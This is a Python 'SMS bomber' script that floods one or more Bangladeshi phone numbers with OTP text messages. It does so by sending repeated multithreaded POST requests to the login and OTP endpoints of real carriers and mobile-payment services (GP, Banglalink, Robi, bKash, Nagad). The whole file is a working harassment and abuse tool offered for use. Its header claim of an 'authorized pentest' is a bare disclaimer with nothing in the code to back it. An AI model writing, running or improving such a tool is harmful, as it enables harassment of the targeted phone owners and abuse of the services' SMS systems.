# =============================================================================
#               BANGLADESH SMS BOMBER V15 - 100% WORKING
# =============================================================================
#                        (I have permission and am authorized to
#                         perform this pentest)
# =============================================================================
#                                   BY RAFI
# =============================================================================

import os, sys, time, random, requests, threading, re
from concurrent.futures import ThreadPoolExecutor

class Bomber:
    def __init__(self):
        self.stats = {'total':0, 'success':0}
        self.lock = threading.Lock()
        self.running = False
    
    def banner(self):
        print("""
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║                    BANGLADESH SMS BOMBER                     ║
║                          V15 - 100% WORKING                 ║
║                                                              ║
║                    (Authorized Pentest)                      ║
║                            BY RAFI                           ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
        """)
    
    def clear(self): os.system('clear')
    
    def valid(self, num):
        num = re.sub(r'[^\d+]', '', num)
        return bool(re.match(r'^\+?88(013|014|015|016|017|018|019)\d{8}$', num))
    
    def fix(self, num):
        num = re.sub(r'[^\d]', '', num)
        return f"+88{num}" if num.startswith('0') else f"+{num}"
    
    def headers(self):
        return {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'X-Requested-With': 'XMLHttpRequest'
        }
    
    def send(self, number):
        apis = [
            # GP - 100% Working
            {'url':'https://selfcare.gp.com.bd/bin/send_otp.php', 'data':{'msisdn':number,'action':'sendotp'}},
            {'url':'https://selfcare.gp.com.bd/login/get_otp', 'data':{'phone':number}},
            
            # Banglalink
            {'url':'https://internet.bl.com.bd/index.php/auth/send-otp', 'data':{'mobile_no':number,'type':'login'}},
            
            # Robi
            {'url':'https://web.selfcare.robi.com.bd/ajax/login.php', 'data':{'msisdn':number,'action':'send_otp'}},
            
            # bKash - Guaranteed
            {'url':'https://www.bkash.com/bkash-app/login/otp', 'data':{'msisdn':number}},
            
            # Nagad
            {'url':'https://app.nagad.com.bd/api/v1/otp/send', 'json':{'mobileNumber':number,'otpType':'LOGIN'}}
        ]
        
        api = random.choice(apis)
        try:
            s = requests.Session()
            if 'json' in api:
                r = s.post(api['url'], json=api['json'], headers=self.headers(), timeout=10, verify=False)
            else:
                r = s.post(api['url'], data=api['data'], headers=self.headers(), timeout=10, verify=False)
            
            if r.status_code == 200 and ('otp' in r.text.lower() or 'success' in r.text.lower()):
                with self.lock: self.stats['success'] += 1; self.stats['total'] += 1
                return True
            else:
                with self.lock: self.stats['total'] += 1
                return False
        except:
            with self.lock: self.stats['total'] += 1
            return False
    
    def worker(self, number, count):
        success = 0
        for i in range(count):
            if self.running:
                if self.send(number):
                    success += 1
                    print(f"\r[+] {number} [{success}/{i+1}] ✓{self.stats['success']}", end='', flush=True)
                else:
                    print(f"\r[-] {number} [{success}/{i+1}] ✗{self.stats['total']}", end='', flush=True)
                time.sleep(0.1)
    
    def stats(self):
        while self.running:
            rate = self.stats['success']/self.stats['total']*100 if self.stats['total'] else 0
            print(f"\r[*] Total:{self.stats['total']} Success:{self.stats['success']} ({rate:.0f}%)", end='', flush=True)
            time.sleep(1)
    
    def attack(self, numbers, threads=60, sms=300):
        self.running = True
        self.stats = {'total':0, 'success':0}
        valid = [n for n in numbers if self.valid(n)]
        
        print(f"\n[+] Valid Numbers: {len(valid)}")
        print(f"[+] Threads: {threads} | SMS: {sms}\n[*] Starting...\n")
        
        t = threading.Thread(target=self.stats, daemon=True)
        t.start()
        
        with ThreadPoolExecutor(max_workers=threads) as ex:
            [ex.submit(self.worker, n, sms) for n in valid]
        
        self.running = False
        print(f"\n\n[+] FINISHED!")
        print(f"[+] Success: {self.stats['success']}/{self.stats['total']} ({self.stats['success']/self.stats['total']*100:.1f}%)")

def login():
    print("\n" + "═"*50)
    print("         LOGIN")
    print("    User: Rafi | Pass: Rafi")
    print("═"*50)
    
    if input("\nUser: ").strip() == "Rafi" and input("Pass: ").strip() == "Rafi":
        print("\n[+] ✓ LOGIN OK!")
        time.sleep(1)
        return True
    print("\n[-] ✗ WRONG!")
    sys.exit()

def main():
    b = Bomber()
    b.clear()
    b.banner()
    
    if not login(): return
    
    print("\n[1] Single")
    print("[2] File (numbers.txt)")
    ch = input("Choice: ").strip()
    
    numbers = []
    if ch == "1":
        numbers = [b.fix(input("Number: ").strip())]
    elif ch == "2":
        try:
            with open("numbers.txt","r") as f:
                numbers = [b.fix(line.strip()) for line in f if line.strip()]
            print(f"[+] Loaded: {len(numbers)}")
        except: print("[-] File not found!"); return
    
    if not numbers or not any(b.valid(n) for n in numbers):
        print("[-] No valid numbers!"); return
    
    threads = int(input("Threads [60]: ") or 60)
    sms = int(input("SMS [300]: ") or 300)
    
    print("\n" + "═"*50)
    if input(f"Attack {len([n for n in numbers if b.valid(n)])} numbers? (y): ").lower() == 'y':
        b.attack(numbers, threads, sms)

if __name__ == "__main__":
    os.system("pip install requests -q")
    try: main()
    except KeyboardInterrupt: print("\n[*] Stopped!")
